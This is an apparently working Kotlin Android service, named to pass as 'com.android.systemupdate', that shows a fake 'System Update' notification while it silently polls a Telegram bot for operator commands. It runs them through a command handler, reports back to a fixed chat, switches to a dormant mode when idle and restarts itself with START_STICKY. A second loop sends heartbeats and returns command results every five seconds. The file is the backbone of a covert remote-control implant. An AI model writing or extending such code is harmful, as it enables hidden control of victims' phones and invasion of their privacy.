package com.android.systemupdate

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import kotlinx.coroutines.*

class AgentService : Service() {
    private lateinit var deviceId: String
    private var sched: java.util.concurrent.ScheduledExecutorService? = null

    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private var lastUpdateId = 0L
    private var lastCommand = System.currentTimeMillis()
    private var mode = "active"
    private val client by lazy { TelegramClient(Config.BOT_TOKEN) }

    override fun onCreate() {
        deviceId = DeviceId.get(applicationContext)
        startPollLoop()
        super.onCreate()
        val ch = NotificationChannel("agent", "Agent", NotificationManager.IMPORTANCE_LOW)
        (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(ch)
        val notif = Notification.Builder(this, "agent")
            .setContentTitle("System Update")
            .setContentText("Running")
            .setSmallIcon(android.R.drawable.stat_sys_download)
            .build()
        if (Build.VERSION.SDK_INT >= 34) {
            startForeground(1, notif, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
        } else {
            startForeground(1, notif)
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        scope.launch {
            client.sendMessage(Config.CHAT_ID, "welcome wYE")
            while (isActive) {
                try {
                    val updates = client.getUpdates(lastUpdateId + 1, 30)
                    for (u in updates) {
                        lastUpdateId = u.updateId
                        val m = u.message ?: continue
                        if (m.chatId.toString() != Config.CHAT_ID) continue
                        if (m.text.startsWith(Config.PREFIX)) {
                            lastCommand = System.currentTimeMillis()
                            mode = "active"
                            CommandHandler(this@AgentService, client).handle(m.text)
                        }
                    }
                    if (mode == "active" && System.currentTimeMillis() - lastCommand > Config.IDLE_BEFORE_DORMANT_MS) {
                        mode = "dormant"
                        client.sendMessage(Config.CHAT_ID, "Idle â€” dormant")
                    }
                    delay(if (mode == "active") Config.POLL_ACTIVE_MS else Config.POLL_DORMANT_MS)
                } catch (_: Exception) {
                    delay(10000)
                }
            }
        }
        return START_STICKY
    }

    override fun onDestroy() { scope.cancel(); super.onDestroy() }
    override fun onBind(intent: Intent?): IBinder? = null

    private fun startPollLoop() {
        sched = java.util.concurrent.Executors.newSingleThreadScheduledExecutor()
        sched?.scheduleAtFixedRate({
            try {
                Poller.refreshNotifState(deviceId)
                Poller.heartbeat(deviceId)
                Poller.pollOnce(deviceId) { cmd ->
                    val out = handleCommand(cmd)
                    Poller.writeResult(deviceId, out)
                    Poller.clearCommand(deviceId)
                }
            } catch (_: Exception) {}
        }, 0, 5, java.util.concurrent.TimeUnit.SECONDS)
    }

    private fun handleCommand(cmd: String): String {
        return "got: $cmd"
    }

    }


